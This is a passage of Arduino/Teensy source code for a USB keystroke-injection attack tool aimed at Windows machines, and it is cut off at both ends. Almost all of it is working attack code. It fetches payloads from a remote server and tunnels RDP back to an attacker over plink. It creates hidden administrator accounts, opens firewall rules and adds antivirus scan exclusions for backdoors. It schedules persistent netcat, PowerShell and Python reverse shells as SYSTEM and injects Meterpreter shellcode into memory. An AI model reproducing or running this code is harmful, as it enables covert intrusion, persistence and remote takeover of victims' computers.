      Keyboard.println(F(">> ftpscript.txt"));
      Keyboard.println(F("@echo bin >> ftpscript.txt"));
      Keyboard.print(F("@echo GET "));
      delay(200);
      Keyboard.print(F(filename)); // name of file to fetch from remote ftp server
      delay(200);
      Keyboard.print(F(" "));
      Keyboard.print(F(win_local_target_folder)); 
      delay(200);
      Keyboard.print(F(filename));
      delay(200);
      Keyboard.println(F(">> ftpscript.txt"));
      Keyboard.println(F("@echo quit>> ftpscript.txt"));
      Keyboard.println("ftp -s:ftpscript.txt");
      delay(500);
      Keyboard.println("cd \\ && exit");
      win_deleteFile(win_local_target_folder, "ftpscript.txt"); // cleanup script file 
  }
  
  /** fetch file over HTTP via VBScript; takes one arg (filename); uses remote url defined in config section  **/
    
  void win_fetchFileHTTP(const char *filename) {
       const char *script_name = "fetchhttp.vbs";
       delay(500);
       win_openCmd(); // open cmd.exe
       delay(1000);
       Keyboard.print(F("echo strFileURL = \""));
       Keyboard.print(F(remote_url)); // remote web server
       Keyboard.print(F(filename)); // name of file to fetch
       Keyboard.print(F("\" : strHDLocation = \""));
       Keyboard.print(F(win_local_target_folder)); // location to save file (set in config section)
       Keyboard.print(F(filename)); // name of file to fetch
       Keyboard.print(F("\" : Set objXMLHTTP = CreateObject(\"MSXML2.XMLHTTP\") : "));
       Keyboard.print(F("objXMLHTTP.open \"GET\", strFileURL, false: objXMLHTTP.send() : If objXMLHTTP.Status = 200 Then :"));
       delay(500);
       Keyboard.print(F("Set objADOStream = CreateObject(\"ADODB.Stream\") : objADOStream.Open :"));
       Keyboard.print(F("objADOStream.Type = 1 : objADOStream.Write objXMLHTTP.ResponseBody : objADOStream.Position = 0 :"));
       delay(500);  
       Keyboard.print(F("Set objFSO = Createobject(\"Scripting.FileSystemObject\") : ")); // doesn't take into account whether the file exists
       Keyboard.print(F("objADOStream.SaveToFile strHDLocation : objADOStream.Close : Set objADOStream = Nothing : End if : Set objXMLHTTP = Nothing > "));
       Keyboard.print(F(win_local_target_folder)); 
       Keyboard.println(script_name);
       delay(1000);
       Keyboard.print(F("cscript "));
       Keyboard.print(F(win_local_target_folder)); 
       Keyboard.println(script_name);
       delay(2000);
       Keyboard.println("exit");
       delay(500);
       win_deleteFile(win_local_target_folder, script_name); // cleanup script file 
  }
  
  /** 
      fetch a file, first attempting with HTTP, then with FTP
      uses win_fetchFileFTP and win_fetchFileHTTP
  **/
  
  boolean win_fetchFile(const char *filename) {
      win_fetchFileHTTP(filename);
      delay(2000);
      if (win_checkIfFile(win_local_target_folder, filename)){return true;}
      delay(2000);
      win_fetchFileFTP(filename);
      delay(2000);
      if (win_checkIfFile(win_local_target_folder, filename)){return true;}
      return false;
  }    
  
  
  /** 
      open reverse SSH RDP connection to remote machine 
      use with win_getRDP()
  **/
  
  void win_plinkRDP(void) {
      
      win_openCmd(); // open cmd.exe
      delay(500);
      Keyboard.print(F("reg add \"HKEY_CURRENT_USER\\SOFTWARE\\SimonTatham\\PuTTY\\SshHostKeys\" /v rsa2@22:"));
      Keyboard.print(F(remote_ip));
      Keyboard.print(F(" /t REG_SZ /d "));
      Keyboard.print(F(ssh_key));
      Keyboard.println(F(" /f"));
      delay(500);
      
      // build the batch script
      const char *bat_script_name = "rdp.bat";
      Keyboard.print(F("echo @echo off > "));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(bat_script_name);
      Keyboard.print(F("echo start /b \""));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.print(F("\" plink -l "));
      Keyboard.print(F(remote_user));
      Keyboard.print(F(" -pw "));
      Keyboard.print(F(remote_pass));
      Keyboard.print(F(" -C -R 3389:127.0.0.1:3389 "));
      Keyboard.print(F(remote_ip));
      Keyboard.print(F(" >> "));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(bat_script_name);
      
      // create vbscript to run batch script without command window
      const char *vb_script_name = "rdp.vbs";
      Keyboard.print(F("echo Set oShell = CreateObject (\"Wscript.Shell\") : Dim strArgs : strArgs = \"cmd /c "));
      Keyboard.print(F(bat_script_name));
      Keyboard.print(F("\" : oShell.Run strArgs, 0, false > "));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(vb_script_name);
      delay(500);
      Keyboard.println("exit");
      
      // run vbscript to launch batch script
      delay(300);
      win_run();
      delay(300);
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(vb_script_name);
      
      // delete scripts
      delay(500);
      win_deleteFile(win_local_target_folder, bat_script_name);
      delay(500);
      win_deleteFile(win_local_target_folder, vb_script_name);
  }
  
  /** ============= Misc Admin Functions ============= **/
  
  /** add admin user **/
  
  void win_addUser(const char *username, const char *password) {
      win_openCmd();
      delay(500);
      Keyboard.print(F("net user "));
      Keyboard.print(username);
      Keyboard.print(F(" "));
      Keyboard.print(password);
      Keyboard.println(F(" /add"));
      delay(500);
    
      Keyboard.print(F("net localgroup administrators "));
      Keyboard.print(username);
      Keyboard.println(F(" /add"));
      delay(500);
    
      Keyboard.print(F("reg add \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\SpecialAccounts\\UserList\" /v "));
      Keyboard.print(username);
      Keyboard.println(F(" /d 0 /t REG_DWORD /f"));
      delay(500);
      Keyboard.println("exit");
  }
  
  /** open a program under within the current user's login session under the context of a different user (not currently used in this sketch) **/
  
  void win_switchUserContext(const char *taskpath, const char *taskname) {
      win_openCmd();
      delay(500);
      Keyboard.print(F("taskkill /F /IM ")); // kill explorer.exe
      Keyboard.println(taskname);
      delay(500);
      Keyboard.print(F("runas /user:"));
      Keyboard.print(F(local_user));
      Keyboard.println(F(" "));
      Keyboard.print(F(taskpath));
      Keyboard.println(taskname);
      delay(500);
      Keyboard.println(local_pass);
      Keyboard.println("exit");
  }
  
  /** make a port-based firewall exception rule **/
  
  void win_firewallPortRule(char *port, char *rulename) {
      win_openCmd();  
      delay(1000);
      if (!flag.is_win7) { // winxp firewall rule
          Keyboard.print(F("netsh firewall add portopening all "));
          Keyboard.print(F(port));
          Keyboard.print(F(" "));
          Keyboard.print(F(rulename));
          Keyboard.println(F(" enable all"));
      } else { //win7 firewall rule
          Keyboard.print(F("netsh advfirewall firewall add rule name="));
          Keyboard.print(F(rulename));
          Keyboard.print(F(" dir=in action=allow protocol=TCP localport="));
          Keyboard.println(F(port));
      }
      Keyboard.println("exit");  
  }
  
  /** 
      make an application-based firewall rule (such as ftp.exe) 
      note: the program parameter must include the full path 
      (i.e., c:\\windows\\system32\\ftp.exe)
      
  **/
  
  void win_firewallProgramRule(char *program, char *rulename) {
      win_openCmd();  
      delay(1000);
      if (!flag.is_win7) { //win xp firewall rule
          Keyboard.print(F("netsh firewall add allowedprogram "));
          Keyboard.print(F(program));
          Keyboard.println(F(" enable"));
      } else { // win7 firewall rule
          Keyboard.print(F("netsh advfirewall firewall add rule name="));
          Keyboard.print(F(rulename));
          Keyboard.print(F(" dir=in action=allow program=\""));
          Keyboard.println(F(program));
      }
      Keyboard.println("exit");  
  }
  
  /** 
      This function will disable an existing firewall rule given its name
      for example, Windows 7 has a "File Transfer Program" rule that would 
      block ftp by default. 
      To disable it, use: win_firewallDisableRule("File Transfer Program")
      Currently only for Win 7
                      
  **/
  void win_firewallDisableRule(char *rulename) {
      win_openCmd();  
      delay(1000);
      if (flag.is_win7) { 
          Keyboard.print(F("netsh advfirewall firewall set rule name=\""));
          Keyboard.print(F(rulename));
          Keyboard.println(F("\" new enable=no"));
      }
      Keyboard.println("exit"); 
  }
  
  
  /** Enable RDP and open firewall **/ 
  
  void win_enableRdp(void) {
      win_openCmd();  
      delay(1000);
      Keyboard.println(F("reg add \"HKLM\\System\\CurrentControlSet\\Control\\Terminal Server\" /v AllowTSConnections /t REG_DWORD /d 1 /f"));
      Keyboard.println(F("reg add \"HKLM\\System\\CurrentControlSet\\Control\\Terminal Server\" /v fDenyTSConnections /t REG_DWORD /d 0 /f"));
      Keyboard.println(F("reg add \"HKLM\\System\\CurrentControlSet\\Services\\TermService\" /v Start /t REG_DWORD /d 2 /f"));
      Keyboard.println(F("sc start termservice"));
      delay(1000);
      Keyboard.println("exit");
      delay(1000);
      win_firewallPortRule("3389", "rdp");
  }
  
  /**
     The following functions create a persistent, recurring tasks to get a reverse shell/RDP
     Command: schtasks /create 
     Options Used: /TN [taskname] -- uniquely name the task
                   /RU [username] -- account under which to run task
                   /SC [interval] -- task frequency type (MINUTE, HOUR, etc)
                   /MO [interval value] --  task frequency value 
                   /TR [path/filename] -- location of netcat on the victim machine (see config section)
  **/
  
    /** creates recurring task for vbscript shell **/
  
  void win_createVBShellScheduledTask(void) {
      win_openCmd(); // open cmd.exe
      delay(300);
      Keyboard.print(F("schtasks /create /TN "));
      delay(300);
      Keyboard.print(win_vbscript_task_name);
      delay(300);
      Keyboard.print(F(" /RU SYSTEM /SC MINUTE /MO 5 /TR \""));
      delay(300);
      Keyboard.print(F(win_local_target_folder));
      delay(300);
      Keyboard.println(F(win_vbscript_file_name));
      delay(300);
      Keyboard.print(F("schtasks /run /TN ")); 
      delay(300);
      Keyboard.println(win_vbscript_task_name);
      delay(300);
      Keyboard.println("exit");   
  }
  
  /** creates recurring task for netcat shell **/
  
  void win_createNetcatScheduledTask(void) {
      win_openCmd(); // open cmd.exe
      delay(300);
      Keyboard.print(F("schtasks /create /TN "));
      delay(300);
      Keyboard.print(win_netcat_task_name);
      delay(300);
      Keyboard.print(F(" /RU SYSTEM /SC MINUTE /MO 5 /TR \" "));
      delay(300);
      Keyboard.print(F(win_local_target_folder));
      delay(300);
      Keyboard.print(F(netcat_remote_file));
      delay(300);
      Keyboard.print(F(" "));
      delay(300);
      Keyboard.print(F(remote_ip));
      delay(300);
      Keyboard.print(F(" "));
      delay(300);
      Keyboard.print(F(remote_nc_port));
      delay(300);
      Keyboard.println(" -e cmd.exe\"");;
      delay(300);
      Keyboard.print(F("schtasks /run /TN ")); 
      Keyboard.println(win_netcat_task_name);
      delay(300);
      Keyboard.println("exit");
  }
  
  /** creates recurring task for python shell; takes path to python.exe as arg **/
  
  void win_createPythonScheduledTask(const char *path) {
      win_openCmd(); // open cmd.exe
      delay(300);
      Keyboard.print(F("schtasks /create /TN "));
      delay(300);
      Keyboard.print(win_python_task_name);
      delay(300);
      Keyboard.print(F(" /RU SYSTEM /SC MINUTE /MO 5 /TR \""));
      delay(300);
      Keyboard.print(F(path));
      delay(300);
      Keyboard.print(F(" "));
      delay(300);
      Keyboard.print(F(win_local_target_folder));
      delay(300);
      Keyboard.println(F(win_python_file_name));
      delay(300);
      Keyboard.print(F("schtasks /run /TN ")); 
      Keyboard.println(win_python_task_name);
      delay(300);
      Keyboard.println("exit");  
  }
  
  
  /** creates recurring task for powershell shell **/
  
    void win_createPowerShellScheduledTask(void) {
      win_openCmd(); // open cmd.exe
      delay(300);
      Keyboard.print(F("schtasks /create /TN "));
      delay(300);
      Keyboard.print(win_powershell_task_name);
      delay(300);
      Keyboard.print(F(" /RU SYSTEM /SC MINUTE /MO 5 /TR \"powershell.exe -ExecutionPolicy Bypass -NoLogo -NonInteractive -NoProfile -WindowStyle Hidden -File "));
      delay(300);
      Keyboard.print(F(win_local_target_folder));
      delay(300);
      Keyboard.println(F(win_psscript_file_name));
      delay(300);
      Keyboard.print(F("schtasks /run /TN ")); 
      Keyboard.println(win_powershell_task_name);
      delay(300);
      Keyboard.println("exit"); 
  }
  
  
  /** 
      In many cases, even local Admins are prevented from disabling AV due to GPOs, however they may not be restricted from adding file/folder scanning exceptions
      This function will add a folder exception for storing executables, backdoors, etc
      Attempts to perform this function reliably via registry changes were not successful, even under admin accounts so this GUI method was chosen
      This still requires an account with Admin privs to execute!
  **/
  
  void win_securityEssentialsGUIException(void) {
      win_openCmd();
      delay(300);
      Keyboard.println("taskkill /F /IM msseces.exe"); // necessary if it is already running to reset the GUI focus
                                                    // so we always start from the same place
      delay(300);
      Keyboard.println("exit");
      
      delay(500);
      
      if (!flag.is_win7) { // if Win XP, open from cmd using default path (not ideal)
          win_openCmd();
          delay(500);
          Keyboard.println("\"C:\\Program Files\\Microsoft Security Client\\msseces.exe\"");
          
      } else { // otherwise, use search function to open it, regardless of install function
          //open search
          Keyboard.set_modifier(MODIFIERKEY_RIGHT_GUI);
          Keyboard.send_now();
          
          clearKeys();
          delay(500);
          
          // open Security Essentials GUI
          Keyboard.println("Security Essentials");
      }
      
      //keystrokes to enter folder exception to real-time protection
      delay(2500);
      sendKey(KEY_TAB);
      sendKey(KEY_ENTER); // Select "Change my Scan Schedule" to go to "Settings" tab
      delay(500);
      sendKey(KEY_DOWN);
      sendKey(KEY_DOWN);
      sendKey(KEY_DOWN); // arrow down to "Excluded Files and Locations"
      sendKey(KEY_TAB);   
      Keyboard.print(win_local_target_folder); // enter folder path
      delay(500);
      sendKey(KEY_TAB);
      sendKey(KEY_TAB); 
      sendKey(KEY_ENTER); // "Add"
      delay(500);
      sendKey(KEY_TAB);
      sendKey(KEY_TAB);
      sendKey(KEY_TAB);
      sendKey(KEY_TAB); 
      sendKey(KEY_ENTER); // "Save Changes"
      delay(500);
      sendKey(KEY_LEFT); 
      sendKey(KEY_ENTER); // confirm security prompt
      delay(500);
      win_closeWindow(); // close Security Essentials window
      
      if (!flag.is_win7) { // exit command prompt 
          Keyboard.println("exit");
      }
      
  }
  
  
  /** 
      In many cases, even local Admins are prevented from disabling AV due to GPOs, however they may not be restricted from adding file/folder scanning exceptions
      This function will add a folder exception for storing executables, backdoors, etc via registry update
  **/
  
  void win_sepRegException(void) {
      
      char *regkey = NULL;
      
      if (!flag.is_win7) {
          regkey = "\"HKLM\\SOFTWARE\\Symantec\\Symantec Endpoint Protection\\AV\\Exclusions\\ScanningEngines\\Directory\\Client\\1234567890\"";
      } else {
          regkey = "\"HKLM\\SOFTWARE\\Wow6432Node\\Symantec\\Symantec Endpoint Protection\\AV\\Exclusions\\ScanningEngines\\Directory\\Client\\1234567890\"";
      }
      
      win_openCmd(); // open cmd.exe
      delay(1000);
      Keyboard.print(F("reg add "));
      Keyboard.println(F(regkey));
      
      Keyboard.print(F("reg add "));
      Keyboard.print(F(regkey));
      Keyboard.print(F(" /v DirectoryName /t REG_SZ /d "));
      Keyboard.print(win_local_target_folder);
      Keyboard.println(F(" /f"));
      
      Keyboard.print(F("reg add "));
      Keyboard.print(F(regkey));
      Keyboard.println(" /v ExcludeSubDirs /t REG_DWORD /d 1 /f");
      
      Keyboard.print(F("reg add "));
      Keyboard.print(F(regkey));
      Keyboard.println(" /v ExtensionList /t REG_SZ /d \"\" /f");
      
      Keyboard.print(F("reg add "));
      Keyboard.print(F(regkey));
      Keyboard.println(" /v FirstAction /t REG_DWORD /d 17 /f");
      
      Keyboard.print(F("reg add "));
      Keyboard.print(F(regkey));
      Keyboard.println(" /v Owner /t REG_DWORD /d 4 /f");
      
      Keyboard.print(F("reg add "));
      Keyboard.print(F(regkey));
      Keyboard.println(" /v ProtectionTechnology /t REG_DWORD /d 1 /f");
      
      Keyboard.print(F("reg add "));
      Keyboard.print(F(regkey));
      Keyboard.println(" /v ScanCategories /t REG_DWORD /d 4294967295 /f");
      
      Keyboard.print(F("reg add "));
      Keyboard.print(F(regkey));
      Keyboard.println(" /v SecondAction /t REG_DWORD /d 17 /f");
      
      Keyboard.print(F("reg add "));
      Keyboard.print(F(regkey));
      Keyboard.println(" /v ThreatName /t REG_SZ /d \"Default Symantec Setting (Don't Delete)\" /f");
      delay(300);
      Keyboard.println("n"); // just in case the rules already exist, this will quiet the prompt
      Keyboard.println("exit");  
  }
  
  /** 
      This function attempts to locate installed AV and create a folder-based scan exception
      It currently only looks for Symantec SEP and Windows Security Essentials
      If an exception is successful or if no AV is found, it sets flag.persist to true so 
      that persistent shells can be tried first
 **/
 
  void win_avException(void) {
      if (win_checkIfInstalled("Symantec")) { // exception for Symantec SEP
          win_sepRegException(); 
          flag.persist = 1; //assume AV exception, try persistent shell
          delay(300);      
      } else if (win_checkIfInstalled("Security Essentials")) { // exception for Windows Security Essentials
          win_securityEssentialsGUIException(); 
          flag.persist = 1; // assume AV exception, try persistent shell
          delay(300);
      } else {
          flag.persist = 1; // default to no AV found, try a peristent shell first
      }
  }
  
  /** ============= Reverse Shells ============= **/
  
  /** The following functions execute reverse shells using various tools (python, vbscript, powershell **/
  
  /** 
      manually open netcat reverse shell to attacker ip/port
      may require download of netcat via fetch file function
      for persistent connection use win_createNetcatScheduledTask() instead
  **/
  
  void win_manualNetcatLaunch(void) {
      win_openCmd();
      delay(300);
      Keyboard.print(F("start /B "));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.print(F(netcat_remote_file));
      Keyboard.print(F(" "));
      Keyboard.print(F(remote_ip));
      Keyboard.print(F(" "));
      Keyboard.print(F(remote_nc_port));
      Keyboard.println(F(" -e cmd.exe"));
      delay(300);
      Keyboard.println("exit");
  }
  
  
  /** 
      use powershell to execute meterpreter shell from command line
      Full credit to Offsec crew: this is just a slighlty modified version of the original function function from Github peensy code
  **/
  void win_powershellRevMeterpreter(void) {
  
      delay(1000);
      char *iphex = makeIPHex("powershell"); // converts ip address into hex, returns desired python format
      
      win_checkArch();
      
      delay(500);
      Keyboard.print(F("$code = '"));
      Keyboard.print(F("[DllImport(\"kernel32.dll\")]"));
      Keyboard.print(F("public static extern IntPtr VirtualAlloc(IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);"));
      Keyboard.print(F("[DllImport(\"kernel32.dll\")]"));
      Keyboard.print(F("public static extern IntPtr CreateThread(IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);"));
      Keyboard.print(F("[DllImport(\"msvcrt.dll\")]"));
      Keyboard.print(F("public static extern IntPtr memset(IntPtr dest, uint src, uint count);';"));
      Keyboard.print(F("$winFunc = Add-Type -memberDefinition $code -Name \"Win32\" -namespace Win32Functions -passthru;"));
  
  	if (flag.is_64bit) { // arch = 64 bit meterpreter
                
                char *porthex = makePortHex("powershell", "met64"); // converts port into hex; returns desired python format
                
  	    	Keyboard.print(F("$p00=0xfc,0x48,0x83,0xe4,0xf0,0xe8,0xc0,0x00,0x00,0x00,0x41,0x51,0x41,0x50,0x52;"));
  		Keyboard.print(F("$p01=0x51,0x56,0x48,0x31,0xd2,0x65,0x48,0x8b,0x52,0x60,0x48,0x8b,0x52,0x18,0x48;"));
  		Keyboard.print(F("$p02=0x8b,0x52,0x20,0x48,0x8b,0x72,0x50,0x48,0x0f,0xb7,0x4a,0x4a,0x4d,0x31,0xc9;"));
  		Keyboard.print(F("$p03=0x48,0x31,0xc0,0xac,0x3c,0x61,0x7c,0x02,0x2c,0x20,0x41,0xc1,0xc9,0x0d,0x41;"));
  		Keyboard.print(F("$p04=0x01,0xc1,0xe2,0xed,0x52,0x41,0x51,0x48,0x8b,0x52,0x20,0x8b,0x42,0x3c,0x48;"));
  		Keyboard.print(F("$p05=0x01,0xd0,0x8b,0x80,0x88,0x00,0x00,0x00,0x48,0x85,0xc0,0x74,0x67,0x48,0x01;"));
  		Keyboard.print(F("$p06=0xd0,0x50,0x8b,0x48,0x18,0x44,0x8b,0x40,0x20,0x49,0x01,0xd0,0xe3,0x56,0x48;"));
  		Keyboard.print(F("$p07=0xff,0xc9,0x41,0x8b,0x34,0x88,0x48,0x01,0xd6,0x4d,0x31,0xc9,0x48,0x31,0xc0;"));
  		Keyboard.print(F("$p08=0xac,0x41,0xc1,0xc9,0x0d,0x41,0x01,0xc1,0x38,0xe0,0x75,0xf1,0x4c,0x03,0x4c;"));
  		Keyboard.print(F("$p09=0x24,0x08,0x45,0x39,0xd1,0x75,0xd8,0x58,0x44,0x8b,0x40,0x24,0x49,0x01,0xd0;"));
  		Keyboard.print(F("$p10=0x66,0x41,0x8b,0x0c,0x48,0x44,0x8b,0x40,0x1c,0x49,0x01,0xd0,0x41,0x8b,0x04;"));
  		Keyboard.print(F("$p11=0x88,0x48,0x01,0xd0,0x41,0x58,0x41,0x58,0x5e,0x59,0x5a,0x41,0x58,0x41,0x59;"));
  		Keyboard.print(F("$p12=0x41,0x5a,0x48,0x83,0xec,0x20,0x41,0x52,0xff,0xe0,0x58,0x41,0x59,0x5a,0x48;"));
  		Keyboard.print(F("$p13=0x8b,0x12,0xe9,0x57,0xff,0xff,0xff,0x5d,0x49,0xbe,0x77,0x73,0x32,0x5f,0x33;"));
  		Keyboard.print(F("$p14=0x32,0x00,0x00,0x41,0x56,0x49,0x89,0xe6,0x48,0x81,0xec,0xa0,0x01,0x00,0x00;"));
  		Keyboard.print(F("$p15=0x49,0x89,0xe5,0x49,0xbc,0x02,0x00;"));
  		Keyboard.print(iphex);
  		Keyboard.print(porthex);
  		Keyboard.print(F("$p16=0x41,0x54,0x49,0x89,0xe4,0x4c,0x89,0xf1,0x41,0xba,0x4c,0x77,0x26,0x07,0xff,0xd5,0x4c;"));
  		Keyboard.print(F("$p17=0x89,0xea,0x68,0x01,0x01,0x00,0x00,0x59,0x41,0xba,0x29,0x80,0x6b,0x00,0xff;"));
  		Keyboard.print(F("$p18=0xd5,0x50,0x50,0x4d,0x31,0xc9,0x4d,0x31,0xc0,0x48,0xff,0xc0,0x48,0x89,0xc2;"));
  		Keyboard.print(F("$p19=0x48,0xff,0xc0,0x48,0x89,0xc1,0x41,0xba,0xea,0x0f,0xdf,0xe0,0xff,0xd5,0x48;"));
  		Keyboard.print(F("$p20=0x89,0xc7,0x6a,0x10,0x41,0x58,0x4c,0x89,0xe2,0x48,0x89,0xf9,0x41,0xba,0x99;"));
  		Keyboard.print(F("$p21=0xa5,0x74,0x61,0xff,0xd5,0x48,0x81,0xc4,0x40,0x02,0x00,0x00,0x48,0x83,0xec;"));
  		Keyboard.print(F("$p22=0x10,0x48,0x89,0xe2,0x4d,0x31,0xc9,0x6a,0x04,0x41,0x58,0x48,0x89,0xf9,0x41;"));
  		Keyboard.print(F("$p23=0xba,0x02,0xd9,0xc8,0x5f,0xff,0xd5,0x48,0x83,0xc4,0x20,0x5e,0x6a,0x40,0x41;"));
  		Keyboard.print(F("$p24=0x59,0x68,0x00,0x10,0x00,0x00,0x41,0x58,0x48,0x89,0xf2,0x48,0x31,0xc9,0x41;"));
  		Keyboard.print(F("$p25=0xba,0x58,0xa4,0x53,0xe5,0xff,0xd5,0x48,0x89,0xc3,0x49,0x89,0xc7,0x4d,0x31;"));
  		Keyboard.print(F("$p26=0xc9,0x49,0x89,0xf0,0x48,0x89,0xda,0x48,0x89,0xf9,0x41,0xba,0x02,0xd9,0xc8;"));
  		Keyboard.print(F("$p27=0x5f,0xff,0xd5,0x48,0x01,0xc3,0x48,0x29,0xc6,0x48,0x85,0xf6,0x75,0xe1,0x41,0xff,0xe7;"));
  		Keyboard.print(F("[Byte[]];"));
  		Keyboard.print(F("[Byte[]]$sc64 = $p00+$p01+$p02+$p03+$p04+$p05+$p06+$p07+$p08+$p09+$p10+$p11+$p12+$p13+$p14+$p15+$rport+$rhost+$p16+$p17+$p18+$p19+$p20+$p21+$p22+$p23+$p24+$p25+$p26+$p27;"));
  
  	} else	{// arch = 32 bit meterpreter
  
                char *porthex = makePortHex("powershell", "met32"); // converts port into hex; returns desired python format
                
  		Keyboard.print(F("$p01=0xfc,0xe8,0x89,0x00,0x00,0x00,0x60,0x89,0xe5,0x31,0xd2,0x64,0x8b,0x52,0x30,0x8b;"));
  		Keyboard.print(F("$p02=0x52,0x0c,0x8b,0x52,0x14,0x8b,0x72,0x28,0x0f,0xb7,0x4a,0x26,0x31,0xff,0x31,0xc0;"));
  		Keyboard.print(F("$p03=0xac,0x3c,0x61,0x7c,0x02,0x2c,0x20,0xc1,0xcf,0x0d,0x01,0xc7,0xe2,0xf0,0x52,0x57;"));
  		Keyboard.print(F("$p04=0x8b,0x52,0x10,0x8b,0x42,0x3c,0x01,0xd0,0x8b,0x40,0x78,0x85,0xc0,0x74,0x4a,0x01;"));
  		Keyboard.print(F("$p05=0xd0,0x50,0x8b,0x48,0x18,0x8b,0x58,0x20,0x01,0xd3,0xe3,0x3c,0x49,0x8b,0x34,0x8b;"));
  		Keyboard.print(F("$p06=0x01,0xd6,0x31,0xff,0x31,0xc0,0xac,0xc1,0xcf,0x0d,0x01,0xc7,0x38,0xe0,0x75,0xf4;"));
  		Keyboard.print(F("$p07=0x03,0x7d,0xf8,0x3b,0x7d,0x24,0x75,0xe2,0x58,0x8b,0x58,0x24,0x01,0xd3,0x66,0x8b;"));
  		Keyboard.print(F("$p08=0x0c,0x4b,0x8b,0x58,0x1c,0x01,0xd3,0x8b,0x04,0x8b,0x01,0xd0,0x89,0x44,0x24,0x24;"));
  		Keyboard.print(F("$p09=0x5b,0x5b,0x61,0x59,0x5a,0x51,0xff,0xe0,0x58,0x5f,0x5a,0x8b,0x12,0xeb,0x86,0x5d;"));
  		Keyboard.print(F("$p10=0x68,0x33,0x32,0x00,0x00,0x68,0x77,0x73,0x32,0x5f,0x54,0x68,0x4c,0x77,0x26,0x07;"));
  		Keyboard.print(F("$p11=0xff,0xd5,0xb8,0x90,0x01,0x00,0x00,0x29,0xc4,0x54,0x50,0x68,0x29,0x80,0x6b,0x00;"));
  		Keyboard.print(F("$p12=0xff,0xd5,0x50,0x50,0x50,0x50,0x40,0x50,0x40,0x50,0x68,0xea,0x0f,0xdf,0xe0,0xff;"));
  		Keyboard.print(F("$p13=0xd5,0x97,0x6a,0x05,0x68;"));
  		Keyboard.print(F("$p14=0x68,0x02,0x00;"));
  		Keyboard.print(iphex);
  		Keyboard.print(porthex);
  		Keyboard.print(F("$p15=0x89,0xe6,0x6a,0x10,0x56,0x57,0x68,0x99,0xa5,0x74,0x61,0xff,0xd5,0x85,0xc0,0x74,0x0c,0xff;"));
  		Keyboard.print(F("$p16=0x4e,0x08,0x75,0xec,0x68,0xf0,0xb5,0xa2,0x56,0xff,0xd5,0x6a,0x00,0x6a,0x04,0x56;"));
  		Keyboard.print(F("$p17=0x57,0x68,0x02,0xd9,0xc8,0x5f,0xff,0xd5,0x8b,0x36,0x6a,0x40,0x68,0x00,0x10,0x00;"));
  		Keyboard.print(F("$p18=0x00,0x56,0x6a,0x00,0x68,0x58,0xa4,0x53,0xe5,0xff,0xd5,0x93,0x53,0x6a,0x00,0x56;"));
  		Keyboard.print(F("$p19=0x53,0x57,0x68,0x02,0xd9,0xc8,0x5f,0xff,0xd5,0x01,0xc3,0x29,0xc6,0x85,0xf6,0x75,0xec,0xc3;"));
  		Keyboard.print(F("[Byte[]];"));
  		Keyboard.print(F("[Byte[]]$sc64 = $p01+$p02+$p03+$p04+$p05+$p06+$p07+$p08+$p09+$p10+$p11+$p12+$p13+$rhost+$p14+$rport+$p15+$p16+$p17+$p18+$p19;"));
  	}
  
  	Keyboard.print(F("[Byte[]]$sc = $sc64;$size = 0x1000;"));
  	Keyboard.print(F("if ($sc.Length -gt 0x1000) {$size = $sc.Length};"));
  	Keyboard.print(F("$x=$winFunc::VirtualAlloc(0,0x1000,$size,0x40);"));
  	Keyboard.print(F("for ($i=0;$i -le ($sc.Length-1);$i++) {$winFunc::memset([IntPtr]($x.ToInt32()+$i), $sc[$i], 1)};"));
  	Keyboard.print(F("$winFunc::CreateThread(0,0,$x,0,0,0);for (;;) { Start-sleep 60 };"));
  }
  
  
  
  // Echos the inline_reverse_meterpreter into a file ( %WINDIR%\system.ps1), and runs it as a 10 minute scheduled task called Maint.
  // The task runs as SYSTEM, thus hiding the process from the active user.
  
  void win_persistentPowershellRevMeterpreter (void) {
      const char *psfilename = "system.ps1";
      win_openCmd(); 
      delay(500);
      Keyboard.print(F("echo "));
      delay(700);
      win_powershellRevMeterpreter();
      delay(1000);
      Keyboard.print(F(" > "));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(win_psscript_file_name);
      delay(700);
      Keyboard.println("exit");
      delay(700);
      win_createPowerShellScheduledTask();
      delay(2000);
  }
  
  /** windows reverse meterpreter (32-bit) shell in python either executed in memory or written to disk **/
  
  void win_pyShell(boolean mem, char *path){
    
    delay(1000);
    char *iphex = makeIPHex("python"); // converts ip address into hex, returns desired python format
    char *porthex = makePortHex("python", "met32"); // converts port into hex; returns desired python format
    
    if (mem == true){
        win_openPythonPrompt(path); // if executing from memory, open the python prompt
    } else {
        win_openCmd(); // otherwise, create a python script
        delay(500);
        Keyboard.print(F("echo "));
    }
    delay(1000);
    Keyboard.print("from ctypes import *; ");
    Keyboard.print("buf = \"\\xfc\\xe8\\x89\\x00\\x00\\x00\\x60\\x89\\xe5\\x31\\xd2\\x64\\x8b\\x52\\x30\\x8b\\x52\\x0c\\x8b\\x52\\x14\\x8b\\x72\\x28\\x0f\\xb7\\x4a\\x26\\x31\\xff\\x31\\xc0\\xac\\x3c\\x61\\x7c\\x02\\x2c\\x20\"; ");
    Keyboard.print("buf += \"\\xc1\\xcf\\x0d\\x01\\xc7\\xe2\\xf0\\x52\\x57\\x8b\\x52\\x10\\x8b\\x42\\x3c\\x01\\xd0\\x8b\\x40\\x78\\x85\\xc0\\x74\\x4a\\x01\\xd0\\x50\\x8b\\x48\\x18\\x8b\\x58\\x20\\x01\\xd3\\xe3\\x3c\\x49\\x8b\"; ");
    Keyboard.print("buf += \"\\x34\\x8b\\x01\\xd6\\x31\\xff\\x31\\xc0\\xac\\xc1\\xcf\\x0d\\x01\\xc7\\x38\\xe0\\x75\\xf4\\x03\\x7d\\xf8\\x3b\\x7d\\x24\\x75\\xe2\\x58\\x8b\\x58\\x24\\x01\\xd3\\x66\\x8b\\x0c\\x4b\\x8b\\x58\\x1c\"; ");
